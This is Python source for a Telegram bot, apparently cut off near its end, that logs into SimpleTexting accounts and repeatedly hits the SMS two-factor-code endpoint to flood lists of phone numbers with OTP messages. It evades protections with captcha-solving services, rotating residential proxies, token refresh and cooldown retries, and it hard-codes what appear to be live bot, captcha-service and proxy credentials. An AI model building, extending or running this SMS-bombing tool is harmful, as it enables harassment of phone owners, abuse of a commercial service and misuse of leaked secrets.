"""
SimpleTexting OTP Blast Bot — Fully Concurrent Edition
=======================================================
• 10 users run simultaneously — zero slowdown, no queue
• Per-user RESEND_COUNT & RESEND_WAIT (set via /settings)
• Real server proof after EVERY send & resend
• 2Captcha (primary) + CapMonster (fallback) for login
• Auto token rotation, CSRF refresh, session healing
"""

import asyncio
import html
import json
import re
import time
import uuid
from concurrent.futures import ThreadPoolExecutor

import requests
from telegram import BotCommand, InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ─── GLOBAL CONFIG ────────────────────────────────────────────────────────────
BOT_TOKEN          = "9091255560:AAHoUyBg_HmaRpOi5uDUm5EgAAv-1tx8gbk"
TWOCAPTCHA_KEY     = "98730eee20f06e46fb9c9501c0f63de3"
CAPMONSTER_KEY     = "252d26181906e0d3a59acd795120e770"
RECAPTCHA_SITE_KEY = "6LfSp-QZAAAAAE8zqBp7wjg1mrvwwZE8fNddtdaJ"
RECAPTCHA_URL      = "https://app2.simpletexting.com/auth"
BASE_URL           = "https://app2.simpletexting.com"

# DataImpulse Residential Proxy (auto unique sticky IP per user/account)
PROXY_HOST         = "gw.dataimpulse.com"
PROXY_PORT         = 823
PROXY_USER         = "734a2a55f1221e4c3527"
PROXY_PASS         = "6abbf76a6128772e"

# Default per-user resend settings (each user can override via /settings)
DEFAULT_RESEND_COUNT = 14
DEFAULT_RESEND_WAIT  = 60   # seconds

# Thread pool — enough threads so 10+ concurrent users never block each other
EXECUTOR = ThreadPoolExecutor(max_workers=100)

# ─── STATES ───────────────────────────────────────────────────────────────────
STATE_IDLE            = "idle"
STATE_AWAIT_EMAIL     = "await_email"
STATE_AWAIT_PASSWORD  = "await_password"
STATE_AWAIT_NUMBERS   = "await_numbers"
STATE_AWAIT_RC        = "await_rc"     # awaiting RESEND_COUNT input
STATE_AWAIT_RW        = "await_rw"     # awaiting RESEND_WAIT input
STATE_AWAIT_PROXY     = "await_proxy"  # awaiting custom proxy / IP input

# ─── SESSION STORE ─────────────────────────────────────────────────────────────
user_sessions: dict = {}


def _build_dataimpulse_url(sessid: str) -> str:
    return f"http://{PROXY_USER}__sessid.{sessid}:{PROXY_PASS}@{PROXY_HOST}:{PROXY_PORT}"


def _apply_proxy(sd: dict) -> None:
    url = sd.get("proxy_url")
    if url:
        sd["session"].proxies.update({"http": url, "https": url})
    else:
        sd["session"].proxies.clear()


def _parse_proxy_input(raw: str) -> tuple[str | None, str, str]:
    """
    Parse user proxy input into (proxy_url, mode, label).
    Supports:
      - off / none / direct
      - http(s)://user:pass@host:port  or  socks5://...
      - host:port:user:pass
      - user:pass@host:port
      - host:port
      - <tag>  (uses DataImpulse with __sessid.<tag>)
    """
    s = raw.strip()
    low = s.lower()
    if low in ("off", "none", "direct", "disable"):
        return None, "off", "Direct (No Proxy)"

    if "://" in s:
        return s, "custom", s.split("@")[-1]

    if "@" in s:
        url = f"http://{s}"
        return url, "custom", s.split("@")[-1]

    parts = s.split(":")
    if len(parts) == 4:
        host, port, user, pwd = parts
        url = f"http://{user}:{pwd}@{host}:{port}"
        return url, "custom", f"{host}:{port} ({user})"
    if len(parts) == 2 and parts[1].isdigit():
        url = f"http://{s}"
        return url, "custom", s

    # Treat as DataImpulse sticky session tag
    tag = "".join(c for c in s if c.isalnum() or c in ("_", "-")) or uuid.uuid4().hex[:8]
    return _build_dataimpulse_url(tag), "auto", f"DataImpulse [{tag}]"


def _check_proxy_ip(sd: dict) -> str:
    try:
        r = sd["session"].get("https://api.ipify.org?format=json", timeout=12)
        if r.status_code == 200:
            ip = r.json().get("ip", "unknown")
            sd["proxy_ip"] = ip
            return ip
        return f"HTTP {r.status_code}"
    except Exception as e:
        return f"Error: {e}"


def new_session_data(uid: int = 0) -> dict:
    sessid = f"u{uid}_{uuid.uuid4().hex[:6]}" if uid else uuid.uuid4().hex[:10]
    sd = {
        "session":       requests.Session(),
        "session_id":    str(uuid.uuid4()),
        "csrf":          "",
        "email":         "",
        "password":      "",
        "numbers":       [],
        "logged_in":     False,
        "running":       False,
        "state":         STATE_IDLE,
        "resend_count":  DEFAULT_RESEND_COUNT,
        "resend_wait":   DEFAULT_RESEND_WAIT,
        "status_msg_id": None,
        "loop_task":     None,
        "proxy_mode":    "auto",
        "proxy_sessid":  sessid,
        "proxy_url":     _build_dataimpulse_url(sessid),
        "proxy_label":   f"DataImpulse [{sessid}]",
        "proxy_ip":      "",
    }
    _apply_proxy(sd)
    return sd


def get_sd(uid: int) -> dict:
    if uid not in user_sessions:
        user_sessions[uid] = new_session_data(uid)
    return user_sessions[uid]


# ─── HTTP HELPERS ──────────────────────────────────────────────────────────────
def _build_headers(sd: dict, csrf: str = "") -> dict:
    return {
        "Accept":           "application/json, text/plain, */*",
        "Content-Type":     "application/json",
        "Origin":           BASE_URL,
        "Referer":          f"{BASE_URL}/profile/2fa",
        "User-Agent":       (
            "Mozilla/5.0 (Linux; Android 10; K) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/124.0.0.0 Safari/537.36"
        ),
        "X-Session-Id":     sd["session_id"],
        "X-ST-App-Release": "2026-11-25T10:49:20+00:00",
        "X-ST-App-Type":    "web",
        "X-CSRF-Token":     csrf or sd["csrf"],
    }


def _grab_cookies(sd: dict, r: requests.Response) -> None:
    sess = sd["session"]
    new_jar = requests.cookies.RequestsCookieJar()
    for c in sess.cookies:
        if c.name not in ("st-auth-access", "st-auth-refresh"):
            new_jar.set_cookie(c)
    for c in r.cookies:
        new_jar.set(c.name, c.value, domain="app2.simpletexting.com", path="/")
    try:
        raw_scs = r.raw.headers.getlist("Set-Cookie")
    except Exception:
        sc = r.headers.get("Set-Cookie", "")
        raw_scs = [sc] if sc else []
    for sc in raw_scs:
        if "=" in sc:
            kv = sc.split(";")[0].strip()
            if "=" in kv:
                k, v = kv.split("=", 1)
                new_jar.set(k.strip(), v.strip(),
                            domain="app2.simpletexting.com", path="/")
    sess.cookies = new_jar


# ─── CAPTCHA SOLVERS (blocking — run in executor) ─────────────────────────────
def _solve_2captcha() -> str:
    try:
        r = requests.post("https://2captcha.com/in.php", data={
            "key":        TWOCAPTCHA_KEY,
            "method":     "userrecaptcha",
            "googlekey":  RECAPTCHA_SITE_KEY,
            "pageurl":    RECAPTCHA_URL,
            "version":    "v3",
            "action":     "login",
            "min_score":  "0.9",
            "enterprise": "1",
            "json":       1,
        }, timeout=25).json()
        if r.get("status") != 1:
            return ""
        task_id = r["request"]
        for _ in range(50):
            time.sleep(3)
            res = requests.get(
                f"https://2captcha.com/res.php?key={TWOCAPTCHA_KEY}"
                f"&action=get&id={task_id}&json=1",
                timeout=15,
            ).json()
            if res.get("status") == 1:
                return res["request"]
            if res.get("request") == "ERROR_CAPTCHA_UNSOLVABLE":
                return ""
        return ""
    except Exception:
        return ""


def _solve_capmonster() -> str:
    try:
        r = requests.post("https://api.capmonster.cloud/createTask", json={
            "clientKey": CAPMONSTER_KEY,
            "task": {
                "type":        "RecaptchaV3TaskProxyless",
                "websiteURL":  RECAPTCHA_URL,
                "websiteKey":  RECAPTCHA_SITE_KEY,
                "minScore":    0.9,
                "pageAction":  "login",
                "isEnterprise": True,
            },
        }, timeout=25).json()
        if r.get("errorId") != 0:
            return ""
        task_id = r["taskId"]
        for _ in range(45):
            time.sleep(2.5)
            res = requests.post("https://api.capmonster.cloud/getTaskResult", json={
                "clientKey": CAPMONSTER_KEY,
                "taskId":    task_id,
            }, timeout=15).json()
            if res.get("status") == "ready":
                return res["solution"]["gRecaptchaResponse"]
        return ""
    except Exception:
        return ""


def _get_captcha_token() -> str:
    # Primary: CapMonster
    tok = _solve_capmonster()
    if tok:
        return tok
    # Fallback: 2Captcha
    tok = _solve_2captcha()
    return tok or ""


# ─── ST API CALLS (all blocking — run in executor) ────────────────────────────
def _do_login(sd: dict) -> tuple[bool, str]:
    """Returns (success, detail_string)"""
    token = _get_captcha_token()
    if not token:
        return False, "❌ Captcha solve failed (both 2Captcha + CapMonster)"
    try:
        r = sd["session"].post(
            f"{BASE_URL}/auth-rest/login?discount=false",
            headers=_build_headers(sd),
            json={
                "email":          sd["email"],
                "password":       sd["password"],
                "rememberMe":     True,
                "recaptchaToken": token,
            },
            timeout=25,
        )
        _grab_cookies(sd, r)
        if r.status_code == 200:
            return True, "✅ Login OK (200)"
        return False, f"❌ Login HTTP {r.status_code}: {r.text[:200]}"
    except Exception as e:
        return False, f"❌ Login exception: {e}"


def _get_csrf(sd: dict) -> str:
    try:
        h = _build_headers(sd)
        h.pop("Content-Type", None)
        h["Content-Length"] = "0"
        r = sd["session"].put(
            f"{BASE_URL}/rest/csrf-token", headers=h, data="", timeout=20
        )
        if r.status_code == 200:
            tok = r.json().get("token", "")
            sd["csrf"] = tok
            return tok
    except Exception:
        pass
    return ""


def _rotate_tokens(sd: dict) -> bool:
    try:
        h = _build_headers(sd)
        h.pop("Content-Type", None)
        h["Content-Length"] = "0"
        r = sd["session"].post(
            f"{BASE_URL}/auth-rest/rotate-tokens", headers=h, data="", timeout=20
        )
        if r.status_code == 200:
            _grab_cookies(sd, r)
            return True
    except Exception:
        pass
    return False


def _send_otp(sd: dict, number: str) -> tuple[int, str, dict, int]:
    """
    Returns (status_code, response_body, response_headers, elapsed_ms).
    Handles 401 by rotating token + retrying once.
    """
    def _post():
        return sd["session"].post(
            f"{BASE_URL}/auth-rest/twoFACode/sendTo",
            headers=_build_headers(sd),
            json={"providerType": "SMS", "target": number},
            timeout=25,
        )

    t0 = time.monotonic()
    try:
        r = _post()
        if r.status_code == 401:
            _rotate_tokens(sd)
            _get_csrf(sd)
            r = _post()
        ms = int((time.monotonic() - t0) * 1000)
        return r.status_code, r.text, dict(r.headers), ms
    except Exception as e:
        ms = int((time.monotonic() - t0) * 1000)
        return 0, str(e), {}, ms


# ─── SERVER PROOF FORMATTER ────────────────────────────────────────────────────
def _server_proof(
    action: str,
    number: str,
    status: int,
    body: str,
    headers: dict,
    elapsed_ms: int,
    sd: dict,
) -> str:
    """Build raw server proof with exact HTTP status, server headers, payload & raw JSON response."""
    ts = time.strftime("%H:%M:%S")
    # Pick real server headers (case-insensitive)
    h_low = {k.lower(): v for k, v in (headers or {}).items()}
    srv_date = h_low.get("date", "-")
    ray_id   = h_low.get("cf-ray") or h_low.get("x-request-id") or h_low.get("x-amzn-requestid") or "-"
    server_h = h_low.get("server", "-")

    payload_str = json.dumps({"providerType": "SMS", "target": number})
    raw_body = body.strip() if body else "<empty>"
    if len(raw_body) > 500:
        raw_body = raw_body[:500] + "…"

    status_icon = "✅" if status == 200 else ("⚠️" if status == 403 else "❌")

    return (
        f"<b>🧾 REAL SERVER PROOF</b> [{ts}]\n"
        f"┣ <b>Action:</b> <code>{html.escape(action)}</code>\n"
        f"┣ <b>Endpoint:</b> <code>POST /auth-rest/twoFACode/sendTo</code>\n"
        f"┣ <b>Status:</b> {status_icon} <code>HTTP {status}</code> ({elapsed_ms}ms)\n"
        f"┣ <b>Server Date:</b> <code>{html.escape(str(srv_date))}</code>\n"
        f"┣ <b>Server / Ray:</b> <code>{html.escape(str(server_h))} | {html.escape(str(ray_id))}</code>\n"
        f"┣ <b>Session-Id:</b> <code>{html.escape(sd.get('session_id', '-'))}</code>\n"
        f"┣ <b>Payload:</b> <code>{html.escape(payload_str)}</code>\n"
        f"┗ <b>Raw Server Response:</b>\n"
        f"<pre>{html.escape(raw_body)}</pre>"
    )


# ─── PROGRESS BAR ──────────────────────────────────────────────────────────────
def _bar(done: int, total: int, width: int = 14) -> str:
    filled = int(width * done / total) if total else 0
    pct    = int(100 * done / total) if total else 0
    return f"[{'█' * filled}{'░' * (width - filled)}] {pct}%"


# ─── KEYBOARDS ─────────────────────────────────────────────────────────────────
def _stop_kb():
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("🛑 STOP", callback_data="stop_blast")
    ]])


def _main_menu_kb(sd: dict):
    rows = [
        [InlineKeyboardButton("➕ Add Numbers",    callback_data="add_numbers")],
        [InlineKeyboardButton("🧹 Clear Numbers",  callback_data="clear_numbers")],
        [
            InlineKeyboardButton("⚙️ Settings",   callback_data="open_settings"),
            InlineKeyboardButton("🌐 Proxy / IP", callback_data="open_proxy"),
        ],
        [InlineKeyboardButton("🔑 Change Account", callback_data="change_account")],
    ]
    if sd["numbers"]:
        rows.append([InlineKeyboardButton("⚡ START BLAST ⚡", callback_data="start_blast")])
    return InlineKeyboardMarkup(rows)


def _proxy_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 New IP (Rotate)",       callback_data="proxy_rotate")],
        [InlineKeyboardButton("✏️ Input Custom Proxy/IP", callback_data="proxy_input")],
        [InlineKeyboardButton("🔍 Check Current IP",      callback_data="proxy_check")],
        [InlineKeyboardButton("🚫 Disable Proxy",         callback_data="proxy_off")],
        [InlineKeyboardButton("🔙 Back",                  callback_data="back_menu")],
    ])


def _proxy_status_text(sd: dict) -> str:
    ip_line = f"\n🌍 <b>Live IP:</b> <code>{sd['proxy_ip']}</code>" if sd.get("proxy_ip") else ""
    return (
        f"🌐 <b>Proxy / IP Settings</b>\n\n"
        f"📡 <b>Mode:</b> <code>{sd.get('proxy_mode', 'auto')}</code>\n"
        f"🔗 <b>Active:</b> <code>{sd.get('proxy_label', 'Direct')}</code>"
        f"{ip_line}\n\n"
        f"<i>Each user gets a unique sticky IP automatically.</i>"
    )


def _extract_numbers(raw: str) -> list[str]:
    """
    Extract phone numbers from bulk text (with or without '+' sign).
    Supports newline, comma, semicolon, or space-separated numbers.
    Normalizes all numbers to '+<digits>'.
    """
    found = []
    seen = set()
    # Split on newlines, commas, semicolons first
    for chunk in re.split(r"[\r\n,;]+", raw):
        chunk = chunk.strip()
        if not chunk:
            continue
        # If chunk has spaces, check if it's multiple space-separated numbers
        # vs one number with spaces (e.g. "+213 555 123 456")
        tokens = chunk.split()
        if len(tokens) > 1 and all(len(re.sub(r"\D", "", t)) >= 7 for t in tokens):
            candidates = tokens
        else:
            candidates = [chunk]

        for cand in candidates:
            cleaned = re.sub(r"[\s\-\(\)\.]+", "", cand.strip())
            if cleaned.startswith("+"):
                cleaned = cleaned[1:]
            if cleaned.isdigit() and 7 <= len(cleaned) <= 16:
                num = f"+{cleaned}"
                if num not in seen:
                    seen.add(num)
                    found.append(num)
    return found


def _queue_numbers(sd: dict, raw: str) -> tuple[int, list[str]]:
    """Extract and append new numbers to this user's queue. Returns (detected_count, added_list)."""
    detected = _extract_numbers(raw)
    added = []
    for n in detected:
        if n not in sd["numbers"]:
            sd["numbers"].append(n)
            added.append(n)
    return len(detected), added


# ─── OTP BLAST LOOP ────────────────────────────────────────────────────────────
async def _run_blast(context: ContextTypes.DEFAULT_TYPE, uid: int) -> None:
    sd         = get_sd(uid)
    rc         = sd["resend_count"]
    rw         = sd["resend_wait"]
    sent_total = 0
    done_nums  = 0
    loop       = asyncio.get_event_loop()

    # Main status message (editable)
    try:
        status_msg = await context.bot.send_message(
            chat_id=uid,
            text=(
                f"🚀 <b>Blast starting…</b>\n"
                f"📋 Queue: <b>{len(sd['numbers'])}</b>  |  🔁 Resends: <b>{rc}</b>  |  ⏱ Wait: <b>{rw}s</b>"
            ),
            parse_mode="HTML",
            reply_markup=_stop_kb(),
        )
        sd["status_msg_id"] = status_msg.message_id
    except Exception:
        sd["running"] = False
        return

    async def _edit_status(text: str):
        try:
            await context.bot.edit_message_text(
                chat_id=uid,
                message_id=sd["status_msg_id"],
                text=text,
                parse_mode="HTML",
                reply_markup=_stop_kb(),
            )
        except Exception:
            pass

    async def _proof(action: str, number: str, status: int, body: str, headers: dict, ms: int):
        """Send raw server proof as a separate message so it's always visible."""
        try:
            await context.bot.send_message(
                chat_id=uid,
                text=_server_proof(action, number, status, body, headers, ms, sd),
                parse_mode="HTML",
            )
        except Exception:
            pass

    was_stopped = False
    try:
        while sd.get("running") and sd["numbers"]:
            number     = sd["numbers"][0]
            rem_nums   = len(sd["numbers"])
            total_nums = done_nums + rem_nums
            total_otps = total_nums * (rc + 1)

            # ── INITIAL SEND ──────────────────────────────────────────────────
            await _edit_status(
                f"📡 <b>OTP Blast</b>\n{_bar(sent_total, total_otps)}\n\n"
                f"📌 <b>Current:</b> <code>{number}</code>\n"
                f"📊 <b>Number:</b> {done_nums + 1}/{total_nums} (Queue: {rem_nums})\n"
                f"🔄 <b>Initial send…</b>"
            )

            status, body, hdrs, ms = await loop.run_in_executor(
                EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
            )
            await _proof("INITIAL SEND", number, status, body, hdrs, ms)

            if not sd.get("running"):
                break

            # If cooldown active on initial send, wait and retry
            if status == 403:
                try:
                    ec = json.loads(body).get("errorCode", "")
                except Exception:
                    ec = ""
                if "TIME_HAS_NOT_EXPIRED" in ec or "TIME_HAS_NOT_EXPIRED" in body:
                    await _edit_status(
                        f"📡 <b>OTP Blast</b>\n{_bar(sent_total, total_otps)}\n\n"
                        f"📌 <code>{number}</code>\n"
                        f"⚠️ <i>Cooldown active — waiting {rw}s…</i>"
                    )
                    await asyncio.sleep(rw)
                    if not sd.get("running"):
                        break
                    status, body, hdrs, ms = await loop.run_in_executor(
                        EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
                    )
                    await _proof("INITIAL SEND (retry)", number, status, body, hdrs, ms)

            sent_total += 1
            completed_all_resends = True

            # ── RESEND LOOP ───────────────────────────────────────────────────
            for resend_i in range(1, rc + 1):
                if not sd.get("running"):
                    completed_all_resends = False
                    break

                rem_nums   = len(sd["numbers"])
                total_nums = done_nums + rem_nums
                total_otps = total_nums * (rc + 1)
                eta_secs   = max(0, (total_otps - sent_total) * rw)
                eta_min    = eta_secs // 60

                await _edit_status(
                    f"📡 <b>OTP Blast Running</b>\n"
                    f"{_bar(sent_total, total_otps)}\n\n"
                    f"📌 <b>Current:</b> <code>{number}</code>\n"
                    f"🔁 <b>Resend:</b> {resend_i}/{rc}\n"
                    f"📊 <b>Number:</b> {done_nums + 1}/{total_nums} (Queue: {rem_nums})\n"
                    f"✅ <b>OTPs Sent:</b> {sent_total}/{total_otps}\n"
                    f"⏱ <b>ETA:</b> ~{eta_min} min\n\n"
                    f"⚡ <i>Running — next resend in {rw}s…</i>"
                )

                await asyncio.sleep(rw)

                if not sd.get("running"):
                    completed_all_resends = False
                    break

                # Rotate token every 5 resends to keep session alive
                if resend_i % 5 == 0:
                    await loop.run_in_executor(EXECUTOR, lambda s=sd: _rotate_tokens(s))
                    await loop.run_in_executor(EXECUTOR, lambda s=sd: _get_csrf(s))

                # Do the resend
                status, body, hdrs, ms = await loop.run_in_executor(
                    EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
                )
                await _proof(f"RESEND #{resend_i}", number, status, body, hdrs, ms)

                # Handle cooldown on resend
                if status == 403:
                    try:
                        ec = json.loads(body).get("errorCode", "")
                    except Exception:
                        ec = ""
                    if "TIME_HAS_NOT_EXPIRED" in ec or "TIME_HAS_NOT_EXPIRED" in body:
                        await asyncio.sleep(15)
                        if sd.get("running"):
                            status, body, hdrs, ms = await loop.run_in_executor(
                                EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
                            )
                            await _proof(f"RESEND #{resend_i} (cooldown retry)", number, status, body, hdrs, ms)

                sent_total += 1

            # Remove number from queue as soon as its resends finish
            if completed_all_resends:
                if number in sd["numbers"]:
                    sd["numbers"].remove(number)
                done_nums += 1

        was_stopped = not sd.get("running")
    except asyncio.CancelledError:
        was_stopped = True
    finally:
        sd["running"] = False
        sd["loop_task"] = None

        summary = (
            f"{'🛑' if was_stopped else '✅'} <b>{'Stopped Instantly!' if was_stopped else 'All Done!'}</b>\n\n"
            f"📊 Completed numbers: <b>{done_nums}</b>\n"
            f"📋 Remaining in queue: <b>{len(sd['numbers'])}</b>\n"
            f"📨 OTPs sent: <b>{sent_total}</b>\n\n"
            f"Use /start to run again or paste new numbers directly."
        )
        try:
            await context.bot.edit_message_text(
                chat_id=uid,
                message_id=sd["status_msg_id"],
                text=summary,
                parse_mode="HTML",
            )
        except Exception:
            pass


# ─── SHOW MAIN MENU ────────────────────────────────────────────────────────────
async def _show_menu(bot, uid: int, chat_id: int, sd: dict) -> None:
    nums_line   = f"\n📋 <b>Numbers:</b> {len(sd['numbers'])}" if sd["numbers"] else ""
    email_line  = f"\n👤 <b>Account:</b> <code>{sd['email']}</code>" if sd["email"] else ""
    proxy_line  = f"\n🌐 <b>Proxy:</b> <code>{sd.get('proxy_label', 'Direct')}</code>"
    config_line = f"\n⚙️ <b>Resends:</b> {sd['resend_count']}  |  ⏱ <b>Wait:</b> {sd['resend_wait']}s"

    await bot.send_message(
        chat_id=chat_id,
        text=f"🎛 <b>Main Panel</b>{email_line}{nums_line}{proxy_line}{config_line}\n\nChoose an action:",
        reply_markup=_main_menu_kb(sd),
        parse_mode="HTML",
    )


# ─── /start ────────────────────────────────────────────────────────────────────
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    sd  = get_sd(uid)

    if sd.get("running"):
        await update.message.reply_text(
            "⚡ <b>Blast is still running!</b>\nPress 🛑 STOP first.",
            parse_mode="HTML",
        )
        return

    if sd.get("logged_in"):
        # Already logged in — just reset numbers
        sd["numbers"] = []
        sd["state"]   = STATE_IDLE
        await update.message.reply_text(
            f"🔄 <b>Restarted!</b>\n"
            f"👤 Still logged in as <code>{sd['email']}</code>\n"
            f"📋 Numbers cleared.",
            parse_mode="HTML",
        )
        await _show_menu(context.bot, uid, update.message.chat_id, sd)
        return

    # Fresh login (preserve custom proxy/settings if already set)
    old_rc = sd.get("resend_count", DEFAULT_RESEND_COUNT)
    old_rw = sd.get("resend_wait", DEFAULT_RESEND_WAIT)
    old_pm = sd.get("proxy_mode")
    old_pu = sd.get("proxy_url")
    old_pl = sd.get("proxy_label")
    old_ps = sd.get("proxy_sessid")
    user_sessions[uid] = new_session_data(uid)
    sd = get_sd(uid)
    sd["resend_count"] = old_rc
    sd["resend_wait"]  = old_rw
    if old_pm == "custom" or old_pm == "off":
        sd["proxy_mode"]   = old_pm
        sd["proxy_url"]    = old_pu
        sd["proxy_label"]  = old_pl
        sd["proxy_sessid"] = old_ps
        _apply_proxy(sd)
    sd["state"] = STATE_AWAIT_EMAIL
    await update.message.reply_text(
        f"🔐 <b>SimpleTexting OTP Bot</b>\n"
        f"🌐 <b>Proxy:</b> <code>{sd['proxy_label']}</code>\n\n"
        f"Enter your <b>SimpleTexting Email:</b>",
        parse_mode="HTML",
    )


# ─── /proxy ────────────────────────────────────────────────────────────────────
async def cmd_proxy(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    sd  = get_sd(uid)
    await update.message.reply_text(
        _proxy_status_text(sd),
        reply_markup=_proxy_kb(),
        parse_mode="HTML",
    )


# ─── /settings ─────────────────────────────────────────────────────────────────
async def cmd_settings(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    sd  = get_sd(uid)
    kb  = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"🔁 RESEND_COUNT = {sd['resend_count']}", callback_data="set_rc")],
        [InlineKeyboardButton(f"⏱ RESEND_WAIT  = {sd['resend_wait']}s", callback_data="set_rw")],
        [InlineKeyboardButton("🔙 Back",                                  callback_data="back_menu")],
    ])
    await update.message.reply_text(
        f"⚙️ <b>Settings</b>\n\n"
        f"🔁 <b>RESEND_COUNT</b> = {sd['resend_count']}  — how many resends per number\n"
        f"⏱ <b>RESEND_WAIT</b>  = {sd['resend_wait']}s — wait between resends\n\n"
        f"Tap to change:",
        reply_markup=kb,
        parse_mode="HTML",
    )


# ─── BUTTON HANDLER ────────────────────────────────────────────────────────────
async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    try:
        await query.answer()
    except Exception:
        pass
    uid  = update.effective_user.id
    sd   = get_sd(uid)
    data = query.data

    if data == "add_numbers":
        sd["state"] = STATE_AWAIT_NUMBERS
        await query.message.reply_text(
            "📋 <b>Send your numbers now.</b>\n\n"
            "• Send a <b>.txt file</b> (one number per line)\n"
            "• Or paste numbers directly (one per line)\n\n"
            "Format: <code>+213XXXXXXXXX</code>",
            parse_mode="HTML",
        )

    elif data == "clear_numbers":
        if not sd["numbers"]:
            await query.message.reply_text("ℹ️ No numbers to clear.")
            return
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("✅ Yes", callback_data="confirm_clear_yes"),
            InlineKeyboardButton("❌ No",  callback_data="confirm_clear_no"),
        ]])
        await query.message.reply_text(
            f"⚠️ Clear <b>{len(sd['numbers'])}</b> numbers?",
            reply_markup=kb, parse_mode="HTML",
        )

    elif data == "confirm_clear_yes":
        sd["numbers"] = []
        await query.message.reply_text("🧹 Numbers cleared!")
        await _show_menu(context.bot, uid, query.message.chat_id, sd)

    elif data == "confirm_clear_no":
        await query.message.reply_text("👍 Cancelled.")
        await _show_menu(context.bot, uid, query.message.chat_id, sd)

    elif data == "open_settings":
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"🔁 RESEND_COUNT = {sd['resend_count']}", callback_data="set_rc")],
            [InlineKeyboardButton(f"⏱ RESEND_WAIT  = {sd['resend_wait']}s", callback_data="set_rw")],
            [InlineKeyboardButton("🔙 Back", callback_data="back_menu")],
        ])
        await query.message.reply_text(
            f"⚙️ <b>Settings</b>\n\n"
            f"🔁 <b>RESEND_COUNT</b> = {sd['resend_count']}\n"
            f"⏱ <b>RESEND_WAIT</b>  = {sd['resend_wait']}s\n\n"
            "Tap a button to change:",
            reply_markup=kb, parse_mode="HTML",
        )

    elif data == "set_rc":
        sd["state"] = STATE_AWAIT_RC
        await query.message.reply_text(
            f"🔁 Current RESEND_COUNT = <b>{sd['resend_count']}</b>\n\n"
            "Send a number (1–50):",
            parse_mode="HTML",
        )

    elif data == "set_rw":
        sd["state"] = STATE_AWAIT_RW
        await query.message.reply_text(
            f"⏱ Current RESEND_WAIT = <b>{sd['resend_wait']}s</b>\n\n"
            "Send seconds (10–300):",
            parse_mode="HTML",
        )

    elif data == "back_menu":
        await _show_menu(context.bot, uid, query.message.chat_id, sd)

    elif data == "open_proxy":
        await query.message.reply_text(
            _proxy_status_text(sd),
            reply_markup=_proxy_kb(),
            parse_mode="HTML",
        )

    elif data == "proxy_rotate":
        new_sid = f"u{uid}_{uuid.uuid4().hex[:6]}"
        sd["proxy_mode"]   = "auto"
        sd["proxy_sessid"] = new_sid
        sd["proxy_url"]    = _build_dataimpulse_url(new_sid)
        sd["proxy_label"]  = f"DataImpulse [{new_sid}]"
        sd["proxy_ip"]     = ""
        _apply_proxy(sd)
        loop = asyncio.get_event_loop()
        ip = await loop.run_in_executor(EXECUTOR, lambda: _check_proxy_ip(sd))
        await query.message.reply_text(
            f"🔄 <b>New IP Assigned!</b>\n\n"
            f"🔗 <b>Session:</b> <code>{sd['proxy_label']}</code>\n"
            f"🌍 <b>Live IP:</b> <code>{ip}</code>",
            reply_markup=_proxy_kb(),
            parse_mode="HTML",
        )

    elif data == "proxy_check":
        loop = asyncio.get_event_loop()
        ip = await loop.run_in_executor(EXECUTOR, lambda: _check_proxy_ip(sd))
        await query.message.reply_text(
            f"🔍 <b>IP Check</b>\n\n"
            f"🔗 <b>Proxy:</b> <code>{sd.get('proxy_label', 'Direct')}</code>\n"
            f"🌍 <b>Live IP:</b> <code>{ip}</code>",
            reply_markup=_proxy_kb(),
            parse_mode="HTML",
        )

    elif data == "proxy_input":
        sd["state"] = STATE_AWAIT_PROXY
        await query.message.reply_text(
            "✏️ <b>Send Proxy / IP</b>\n\n"
            "Accepted formats:\n"
            "• <code>host:port:user:pass</code>\n"
            "• <code>user:pass@host:port</code>\n"
            "• <code>http://user:pass@host:port</code>\n"
            "• <code>host:port</code>\n"
            "• Any tag e.g. <code>acc5</code> (auto DataImpulse sticky IP)\n"
            "• <code>off</code> (disable proxy)",
            parse_mode="HTML",
        )

    elif data == "proxy_off":
        sd["proxy_mode"]  = "off"
        sd["proxy_url"]   = None
        sd["proxy_label"] = "Direct (No Proxy)"
        sd["proxy_ip"]    = ""
        _apply_proxy(sd)
        await query.message.reply_text(
            "🚫 <b>Proxy disabled.</b> Using direct server IP.",
            reply_markup=_proxy_kb(),
            parse_mode="HTML",
        )

    elif data == "change_account":
        if sd.get("running"):
            await query.answer("⚠️ Stop the blast first!", show_alert=True)
            return
        user_sessions[uid] = new_session_data(uid)
        sd = get_sd(uid)
        sd["state"] = STATE_AWAIT_EMAIL
        await query.message.reply_text(
            f"🔑 <b>Re-Login</b>\n"
            f"🌐 <b>Fresh IP:</b> <code>{sd['proxy_label']}</code>\n\n"
            f"Enter your <b>SimpleTexting Email:</b>",
            parse_mode="HTML",
        )

    elif data == "start_blast":
        if not sd["numbers"]:
            await query.message.reply_text("❌ No numbers added.")
            return
        if sd.get("running"):
            await query.message.reply_text("⚡ Already running!")
            return
        if not sd.get("logged_in"):
            await query.message.reply_text("❌ Not logged in. Use /start.")
            return
        sd["running"] = True
        sd["loop_task"] = asyncio.create_task(_run_blast(context, uid))

    elif data == "stop_blast":
        task = sd.get("loop_task")
        if sd.get("running") or (task and not task.done()):
            sd["running"] = False
            if task and not task.done():
                task.cancel()
            await query.message.reply_text("🛑 <b>Bot Stopped Instantly!</b>", parse_mode="HTML")
        else:
            await query.message.reply_text("ℹ️ Not running.")


# ─── TEXT HANDLER ──────────────────────────────────────────────────────────────
async def receive_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid  = update.effective_user.id
    sd   = get_sd(uid)
    text = update.message.text.strip()
    loop = asyncio.get_event_loop()

    # ── Settings input ────────────────────────────────────────────────────────
